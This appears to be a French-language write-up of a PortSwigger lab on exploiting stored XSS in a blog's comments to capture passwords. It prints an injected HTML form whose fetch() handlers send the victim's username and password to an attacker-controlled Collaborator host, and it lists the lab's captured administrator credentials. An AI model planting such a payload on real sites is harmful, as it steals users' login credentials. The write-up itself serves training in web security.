---
icon: code
---

# Capture de mots de passe via XSS

### Exploiting cross-site scripting to capture passwords

{% embed url="https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-capturing-passwords" %}

Ce laboratoire contient une vulnérabilité XSS persistante dans la fonctionnalité de commentaires du blog. Un utilisateur simulé (la victime) consulte tous les commentaires après leur publication. L’objectif pédagogique est d’exploiter cette faille pour exfiltrer le nom d’utilisateur et le mot de passe de la victime, puis se connecter avec ces identifiants.

On injecte dans un commentaire un petit formulaire piégé. Lorsque la victime saisit ses informations, des requêtes `fetch()` envoient les valeurs vers une URL contrôlée par l’attaquant, permettant ainsi la capture des identifiants.

Formulaire injecté

```html
Utilisateur : 
<input name="username" id="username" 
onchange="fetch('https://oa2pwdff52rm383bb9abv5myepkh87ww.oastify.com?username=' + this.value)">
<br><br>

Mot de passe : 
<input name="password" id="password" type="password" 
onchange="fetch('https://oa2pwdff52rm383bb9abv5myepkh87ww.oastify.com?password=' + this.value)">
```

* Le formulaire ci-dessus déclenche l’envoi des champs `username` et `password` vers l’URL d’écoute à chaque modification (`onchange`).

<figure><img src="../../.gitbook/assets/image (424).png" alt=""><figcaption></figcaption></figure>

Identifiants capturés:

* **Nom d’utilisateur :** `administrator`

<figure><img src="../../.gitbook/assets/image (425).png" alt=""><figcaption></figcaption></figure>

* **Mot de passe :** `qzkcz73zlwri7yiwpf31`

<figure><img src="../../.gitbook/assets/image (426).png" alt=""><figcaption></figcaption></figure>
